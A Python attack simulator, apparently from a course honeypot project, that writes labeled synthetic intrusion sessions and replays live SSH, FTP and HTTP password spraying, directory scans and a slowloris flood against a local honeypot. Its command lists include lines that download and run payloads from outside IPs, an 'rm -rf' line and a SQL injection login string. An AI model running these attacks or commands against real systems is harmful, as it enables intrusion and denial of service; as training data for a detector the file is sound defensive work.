"""Attack simulator — two modes.

generate : writes *labeled* synthetic sessions straight to sessions.jsonl
           (fast ground truth for training the ML pipeline — Lab-attack
           distributions modelled on Lectures 2-4 + Labs 1-4 tooling)
live     : replays real attacks over sockets against the running honeypot
           (dashboard / response-engine demo); intended labels go to
           data/logs/intended_labels.jsonl for later supervised eval

usage:
  python -m attacks.simulator generate [--n 2500] [--out data/logs/sessions.jsonl]
  python -m attacks.simulator live --host 127.0.0.1 [--rounds 3]
"""
from __future__ import annotations

import argparse
import itertools
import json
import random
import socket
import string
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from honeypot.schema import Session, now_iso  # noqa: E402

R = random.Random(2026)

# Fixed generation window so `prep` is reproducible: re-running it yields the
# same features and metrics (only volatile inner timestamps differ).
BASE_TS = datetime(2026, 12, 15, tzinfo=timezone.utc).timestamp()

# ---------------- wordlists (rockyou-style, Lab 2 link) ----------------
USERS = ["root", "admin", "ubuntu", "user", "test", "oracle", "postgres",
         "ftpuser", "www-data", "git", "deploy", "backup", "guest", "pi"]
PASSES = ["123456", "password", "12345678", "qwerty", "123456789", "12345",
          "1234", "111111", "1234567", "dragon", "123123", "admin", "letmein",
          "welcome", "monkey", "iloveyou", "root", "toor", "passw0rd", "P@ssw0rd"]
SCAN_PATHS = ["/admin", "/wp-login.php", "/wp-admin", "/.env", "/phpmyadmin",
              "/config.php", "/backup.zip", "/.git/config", "/server-status",
              "/login", "/administrator", "/xmlrpc.php", "/robots.txt", "/.htaccess"]
HUMAN_CMDS = ["whoami", "id", "uname -a", "pwd", "ls", "ls -la", "cd /etc",
              "cat /etc/passwd", "cd ..", "cd /home/admin", "ls -la",
              "cat notes.txt", "cat backup.sh", "history", "env",
              "ifconfig", "netstat -tulpn", "ps aux", "df -h", "free -h",
              "cd /var/www/html", "ls -la", "cat .env", "cat config.php",
              "sudo -l", "cd /tmp", "ls", "find / -name '*.bak' 2>/dev/null"]
EXFIL_CMDS = ["wget http://185.220.101.4/x.sh", "curl -O http://94.102.49.11/bot.elf",
              "chmod +x x.sh", "./x.sh", "crontab -e", "cat /etc/crontab"]
UAS = {"nmap": "Mozilla/5.0 (compatible; Nmap Scripting Engine)",
       "gobuster": "gobuster/3.6", "hydra": "Hydra", "burp": "Mozilla/5.0 BurpSuite",
       "browser": "Mozilla/5.0 (X11; Linux x86_64) Firefox/131.0"}


def _ip() -> str:
    return f"{R.randint(11, 223)}.{R.randint(0, 255)}.{R.randint(0, 255)}.{R.randint(1, 254)}"


def _ts(base: float, offset: float) -> str:
    return time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(base + offset))


def _mk(service: str, label: str, base: float, ip: str | None = None) -> Session:
    s = Session(src_ip=ip or _ip(), src_port=R.randint(1024, 65000), service=service,
                dst_port={"ssh": 22, "ftp": 21, "http": 80}[service], label=label)
    s._t0 = base
    s.start_ts = _ts(base, 0)
    return s


def _done(s: Session, base: float, dur: float) -> Session:
    s.end_ts = _ts(base, dur)
    s.duration_s = round(dur, 3)
    return s


# ---------------- per-class generators ----------------
# Classes intentionally OVERLAP. Real attackers don't fall into clean buckets:
# a low-and-slow brute force looks like a human, a scripted intruder pastes like
# a bot, a scanner sometimes probes a login, a malware drop may leave no upload.
# We model that ambiguity (plus timing/keystroke noise) so the classifier earns a
# realistic macro-F1 instead of saturating at 1.0 on trivially separable toy data.


def _ks(n, flight_mean, flight_std, paste_ratio):
    """Keystroke summary with measurement noise."""
    return {"n_events": n,
            "flight_ms_mean": round(max(5.0, R.gauss(flight_mean, flight_mean * 0.15)), 1),
            "flight_ms_std": round(max(1.0, R.gauss(flight_std, flight_std * 0.2)), 1),
            "paste_ratio": round(min(1.0, max(0.0, R.gauss(paste_ratio, 0.08))), 3)}


def g_recon(base):
    s = _mk(R.choice(["ssh", "ftp", "http"]), "recon", base)
    s.banner_grabbed = True
    if s.service == "http":
        heavy = R.random() < 0.25                 # heavier sweep → overlaps web_recon
        n = R.randint(6, 18) if heavy else R.randint(1, 4)
        for _ in range(n):
            s.add_http("GET", R.choice(["/", "/robots.txt", "/server-status"] + SCAN_PATHS[:5]),
                       UAS["nmap"], R.choice([200, 200, 404]))
    if R.random() < 0.12:                         # pokes a login → overlaps brute force
        s.add_cred(R.choice(USERS), R.choice(PASSES))
    return _done(s, base, R.uniform(0.4, 8.0))


def g_brute_ssh(base):
    s = _mk("ssh", "brute_force_ssh", base)
    slow = R.random() < 0.22                      # low-and-slow → overlaps human/recon
    n = R.randint(3, 9) if slow else R.randint(15, 80)
    for _ in range(n):
        s.add_cred(R.choice(USERS), R.choice(PASSES))
    if R.random() < 0.18:                         # "gets in" and runs a few commands
        for c in R.sample(HUMAN_CMDS, R.randint(1, 4)):
            s.add_command(c, flight_ms_mean=R.uniform(20, 90), paste=R.random() < 0.7)
        s.keystroke = _ks(len(s.commands), 55, 18, 0.8)
    return _done(s, base, R.uniform(4, 70))


def g_brute_http(base):
    s = _mk("http", "brute_force_http", base)
    slow = R.random() < 0.2
    n = R.randint(4, 12) if slow else R.randint(20, 150)
    for _ in range(n):
        s.add_http("POST", "/login", UAS[R.choice(["burp", "hydra", "browser"])], 200)
        s.add_cred(R.choice(USERS + ["admin' OR '1'='1"]), R.choice(PASSES))
    if R.random() < 0.25:                         # also dir-busts → overlaps web_recon
        for _ in range(R.randint(5, 20)):
            s.add_http("GET", R.choice(SCAN_PATHS), UAS["gobuster"], R.choice([404, 403, 200]))
    return _done(s, base, R.uniform(6, 95))


def g_brute_ftp(base):
    """FTP brute force — aggregated per-IP campaign (USER/PASS per attempt,
    optional post-auth poking once the 3rd try 'succeeds')."""
    s = _mk("ftp", "brute_force_ftp", base)
    slow = R.random() < 0.2
    n = R.randint(3, 7) if slow else R.randint(8, 60)
    poked = False
    for i in range(n):
        u, p = R.choice(USERS), R.choice(PASSES)
        s.add_command(f"USER {u}")
        s.add_cred(u, p)
        s.add_command(f"PASS {p}")
        if i == 2 and not poked and R.random() < 0.6:
            poked = True                       # auth succeeded — explore a bit
            for c in R.sample(["SYST", "PWD", "PASV", "LIST",
                               "CWD /var/www/html", "RETR .env", "TYPE I"],
                              R.randint(1, 4)):
                s.add_command(c)
    return _done(s, base, R.uniform(10, 120))


def g_web_recon(base):
    s = _mk("http", "web_recon", base)
    light = R.random() < 0.2                      # few requests → overlaps recon
    n = R.randint(3, 8) if light else R.randint(15, 120)
    for _ in range(n):
        s.add_http("GET", R.choice(SCAN_PATHS) + ("/" if R.random() < 0.1 else ""),
                   UAS[R.choice(["gobuster", "nmap", "browser"])],
                   R.choice([404, 404, 404, 403, 200]))
    if R.random() < 0.22:                         # tries a few logins → overlaps brute_http
        for _ in range(R.randint(2, 8)):
            s.add_http("POST", "/login", UAS["burp"], 200)
            s.add_cred(R.choice(USERS), R.choice(PASSES))
    if R.random() < 0.3:
        s.banner_grabbed = True
    return _done(s, base, R.uniform(4, 75))


def g_malware(base):
    s = _mk("ssh", "malware_delivery", base)
    for _ in range(R.randint(1, 4)):
        s.add_cred(R.choice(USERS), R.choice(PASSES))
    seq = R.sample(HUMAN_CMDS[:12], R.randint(2, 5)) + R.sample(EXFIL_CMDS, R.randint(2, 4))
    human_like = R.random() < 0.25                # typed, not pasted → overlaps human
    for c in seq:
        fm = R.uniform(250, 650) if human_like else R.uniform(15, 60)
        s.add_command(c, flight_ms_mean=fm, paste=(not human_like and R.random() < 0.9))
    if R.random() < 0.8:                          # sometimes no upload lands → overlaps human
        h = "".join(R.choice("0123456789abcdef") for _ in range(64))
        s.add_upload("bot.elf", h, R.randint(20000, 90000))
    s.keystroke = _ks(len(seq), 380 if human_like else 40,
                      90 if human_like else 12, 0.1 if human_like else 0.95)
    return _done(s, base, R.uniform(10, 90))


def g_dos(base):
    kind = R.choice(["slowloris", "syn"])
    s = _mk("http" if kind == "slowloris" else "ssh", "dos_attempt", base)
    low = R.random() < 0.2                        # smaller burst → overlaps the threshold
    s.connections_count = R.randint(8, 24) if low else R.randint(30, 200)
    s.meta["dos_kind"] = kind
    if kind == "slowloris":
        for _ in range(R.randint(10, 80)):
            s.add_http("GET", "/", "slowloris", 0)   # never completes
        return _done(s, base, R.uniform(40, 300))
    return _done(s, base, R.uniform(2, 20))


def g_human(base):
    s = _mk("ssh", "human_intruder", base)
    for _ in range(R.randint(1, 3)):
        s.add_cred(R.choice(USERS), R.choice(PASSES))
    n = R.randint(4, 24)                          # some brief sessions → overlap benign
    cmds = R.sample(HUMAN_CMDS, min(n, len(HUMAN_CMDS)))
    fast = R.random() < 0.25                      # fast typist / pastes → overlaps bot/malware
    flights = []
    for c in cmds:
        fm = R.uniform(20, 90) if fast else max(80.0, R.lognormvariate(5.6, 0.45))
        flights.append(fm)
        s.add_command(c, flight_ms_mean=fm, paste=(fast or R.random() < 0.08))
    if R.random() < 0.15:                         # grabs a tool → overlaps malware
        s.add_command(R.choice(EXFIL_CMDS), flight_ms_mean=R.uniform(30, 120), paste=True)
    s.keystroke = _ks(len(s.commands), 60 if fast else 380,
                      30 if fast else 180, 0.85 if fast else 0.08)
    return _done(s, base, R.uniform(30, 300))


def g_benign(base):
    s = _mk(R.choice(["ssh", "ftp", "http"]), "benign", base)
    s.add_cred("admin", "Sup3rSecure!Pass")
    if s.service == "http":
        for p in ["/", "/login"]:
            s.add_http("GET", p, UAS["browser"], 200)
        if R.random() < 0.3:                      # browses a bit more → overlaps recon
            for _ in range(R.randint(2, 6)):
                s.add_http("GET", R.choice(["/", "/about", "/login", "/dashboard"]),
                           UAS["browser"], 200)
    else:
        for c in R.sample(HUMAN_CMDS[:8], R.randint(1, 6)):
            s.add_command(c, flight_ms_mean=R.uniform(250, 700))
        s.keystroke = _ks(len(s.commands), 450, 150, 0.05)
    return _done(s, base, R.uniform(3, 45))


def g_wild(base):
    """Realistic internet mix: mostly ssh brute-force + scanners + oddballs."""
    kind = R.choices(
        ["brute_ssh", "recon", "web", "weird"],
        weights=[55, 25, 15, 5])[0]
    if kind == "brute_ssh":
        s = g_brute_ssh(base); s.label = "wild"
    elif kind == "recon":
        s = g_recon(base); s.label = "wild"
    elif kind == "web":
        s = g_web_recon(base); s.label = "wild"
    else:
        s = _mk("ssh", "wild", base)
        for _ in range(R.randint(1, 3)):
            s.add_cred(R.choice(USERS), R.choice(PASSES))
        for c in R.sample(["cat /proc/cpuinfo", "busybox", "uname -m",
                           "cd /tmp;wget http://x/b.sh", "/bin/busybox MIRAI",
                           "rm -rf /tmp/*"], R.randint(1, 4)):
            s.add_command(c, flight_ms_mean=R.uniform(10, 90), paste=True)
        _done(s, base, R.uniform(1, 30))
    return s


GEN = {"recon": g_recon, "brute_force_ssh": g_brute_ssh,
       "brute_force_ftp": g_brute_ftp, "brute_force_http": g_brute_http,
       "web_recon": g_web_recon,
       "malware_delivery": g_malware, "dos_attempt": g_dos,
       "human_intruder": g_human, "benign": g_benign, "wild": g_wild}

WEIGHTS = {"recon": 0.12, "brute_force_ssh": 0.18, "brute_force_ftp": 0.08,
           "brute_force_http": 0.12,
           "web_recon": 0.14, "malware_delivery": 0.06, "dos_attempt": 0.08,
           "human_intruder": 0.12, "benign": 0.10}

# Behaviourally confusable neighbours. An attacker's *intent* (the label) does
# not always match its *observable behaviour* (the features): a human intruder
# who downloads a tool looks like malware delivery, a low-and-slow brute force
# looks like a human, a light scan looks like a probe. With probability P_SWAP we
# draw a session from a neighbour's behaviour but keep the true intent label, so
# the classes genuinely overlap and the classifier earns a realistic macro-F1
# instead of saturating at 1.0. Swaps are only accepted when the service matches.
CONFUSE = {
    "brute_force_ssh":  ["human_intruder", "malware_delivery", "dos_attempt"],
    "malware_delivery": ["human_intruder", "brute_force_ssh"],
    "human_intruder":   ["malware_delivery", "brute_force_ssh", "benign"],
    "brute_force_http": ["web_recon"],
    "brute_force_ftp":  ["recon", "benign"],
    "web_recon":        ["brute_force_http", "recon"],
    "recon":            ["web_recon", "benign", "brute_force_ftp"],
    "benign":           ["human_intruder", "recon", "brute_force_ftp"],
    "dos_attempt":      ["brute_force_ssh"],
}
P_SWAP = 0.11


def generate(n: int, out_path: str):
    labels = list(WEIGHTS)
    probs = [WEIGHTS[k] for k in labels]
    base = BASE_TS
    Path(out_path).parent.mkdir(parents=True, exist_ok=True)
    with open(out_path, "a", encoding="utf-8") as f:
        for i in range(n):
            label = R.choices(labels, probs)[0]
            t = base + i * R.uniform(20, 90)
            s = GEN[label](t)
            if R.random() < P_SWAP:
                nb = R.choice(CONFUSE[label])
                s2 = GEN[nb](t)
                if s2.service == s.service:      # keep service consistent
                    s2.label = label             # true intent, neighbour behaviour
                    s = s2
            f.write(json.dumps(s.to_dict(), ensure_ascii=False) + "\n")
    print(f"[sim] wrote {n} labeled sessions -> {out_path}")


def generate_wild(n: int, out_path: str):
    base = BASE_TS - 3600 * 30
    Path(out_path).parent.mkdir(parents=True, exist_ok=True)
    with open(out_path, "a", encoding="utf-8") as f:
        for i in range(n):
            s = g_wild(base + i * R.uniform(15, 80))
            f.write(json.dumps(s.to_dict(), ensure_ascii=False) + "\n")
    print(f"[sim] wrote {n} wild sessions -> {out_path}")


# ---------------- live replay (real sockets → real honeypot) ----------------

def _ssh_probe(host, port):
    try:
        c = socket.create_connection((host, port), 4)
        c.recv(64)
        c.close()
    except OSError:
        pass


def _http_get(host, port, path, ua="Mozilla/5.0"):
    try:
        c = socket.create_connection((host, port), 4)
        c.sendall(f"GET {path} HTTP/1.0\r\nHost: x\r\nUser-Agent: {ua}\r\n\r\n".encode())
        c.recv(2048)
        c.close()
    except OSError:
        pass


def _http_login(host, port, user, pw):
    body = f"username={user}&password={pw}"
    try:
        c = socket.create_connection((host, port), 4)
        c.sendall((f"POST /login HTTP/1.0\r\nHost: x\r\nContent-Length: {len(body)}\r\n"
                   f"Content-Type: application/x-www-form-urlencoded\r\n\r\n{body}").encode())
        c.recv(2048)
        c.close()
    except OSError:
        pass


def _ssh_brute(host, port, user="admin", tries=8):
    """Hydra-style password spray over one SSH transport (paramiko)."""
    try:
        import paramiko
        t = paramiko.Transport(socket.create_connection((host, port), 5))
        t.start_client(timeout=5)
        for pw in PASSES[:tries]:
            if t.is_authenticated():          # honeypot accepts on 3rd try —
                break                         # further auth calls would hang
            try:
                t.auth_password(user, pw)
            except paramiko.AuthenticationException:
                pass
            except Exception:
                break
        t.close()
    except OSError:
        pass


def _ftp_brute(host, port, user="admin", tries=8):
    """FTP USER/PASS spray (stdlib ftplib)."""
    import ftplib
    for pw in PASSES[:tries]:
        try:
            f = ftplib.FTP()
            f.connect(host, port, timeout=5)
            f.login(user, pw)
            f.quit()
            return
        except ftplib.error_perm:
            try:
                f.close()
            except Exception:
                pass
        except OSError:
            return


def _slowloris(host, port, n=25, hold=10):
    socks = []
    try:
        for _ in range(n):
            c = socket.create_connection((host, port), 4)
            c.sendall(b"GET / HTTP/1.1\r\nHost: x\r\n")
            socks.append(c)
        end = time.time() + hold
        while time.time() < end:
            for c in socks:
                try:
                    c.sendall(b"X-a: b\r\n")
                except OSError:
                    pass
            time.sleep(1.5)
    finally:
        for c in socks:
            try:
                c.close()
            except OSError:
                pass


LIVE_ATTACKS = {
    "recon":             ("ssh",  lambda h, p: _ssh_probe(h, p["ssh"])),
    "brute_force_ssh":   ("ssh",  lambda h, p: _ssh_brute(h, p["ssh"])),
    "web_recon":         ("http", lambda h, p: [_http_get(h, p["http"], x, "gobuster/3.6")
                                     for x in SCAN_PATHS[:8]]),
    "brute_force_http":  ("http", lambda h, p: [_http_login(h, p["http"], u, pw)
                                     for u, pw in itertools.product(USERS[:4], PASSES[:4])]),
    "brute_force_ftp":   ("ftp",  lambda h, p: _ftp_brute(h, p["ftp"])),
    "dos_attempt":       ("http", lambda h, p: _slowloris(h, p["http"], 20, 8)),
}

# which honeypot service each attack needs
ATTACK_SERVICE = {k: v[0] for k, v in LIVE_ATTACKS.items()}


def live_one(label: str, host: str, ports: dict):
    """Run one named live attack against the honeypot (used by the GUI console)."""
    fn = LIVE_ATTACKS[label][1]
    intended = Path("data/logs/intended_labels.jsonl")
    intended.parent.mkdir(parents=True, exist_ok=True)
    fn(host, ports)
    with open(intended, "a") as f:
        f.write(json.dumps({"label": label, "ts": now_iso()}) + "\n")


def live(host: str, ports: dict, rounds: int = 3):
    intended = Path("data/logs/intended_labels.jsonl")
    intended.parent.mkdir(parents=True, exist_ok=True)
    script = []
    for r in range(rounds):
        script += [
            ("recon", lambda: _ssh_probe(host, ports["ssh"])),
            ("web_recon", lambda: [_http_get(host, ports["http"], p, "gobuster/3.6")
                                   for p in SCAN_PATHS[:8]]),
            ("brute_force_http", lambda: [_http_login(host, ports["http"], u, p)
                                         for u, p in itertools.product(USERS[:4], PASSES[:4])]),
            ("dos_attempt", lambda: _slowloris(host, ports["http"], 20, 8)),
            ("recon", lambda: _http_get(host, ports["http"], "/", "nmap")),
        ]
    with open(intended, "a") as f:
        for label, fn in script:
            print(f"[sim-live] {label} …")
            fn()
            f.write(json.dumps({"label": label,
                                "ts": now_iso()}) + "\n")
    print("[sim-live] done — check the dashboard / sessions.jsonl")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["generate", "wild", "live"])
    ap.add_argument("--n", type=int, default=2500)
    ap.add_argument("--out", default="data/logs/sessions.jsonl")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--ssh", type=int, default=2222)
    ap.add_argument("--ftp", type=int, default=2121)
    ap.add_argument("--http", type=int, default=8080)
    ap.add_argument("--rounds", type=int, default=3)
    a = ap.parse_args()
    if a.mode == "generate":
        generate(a.n, a.out)
    elif a.mode == "wild":
        generate_wild(a.n, a.out if a.out != "data/logs/sessions.jsonl"
                      else "data/wild/sessions.jsonl")
    else:
        live(a.host, {"ssh": a.ssh, "ftp": a.ftp, "http": a.http}, a.rounds)


if __name__ == "__main__":
    main()
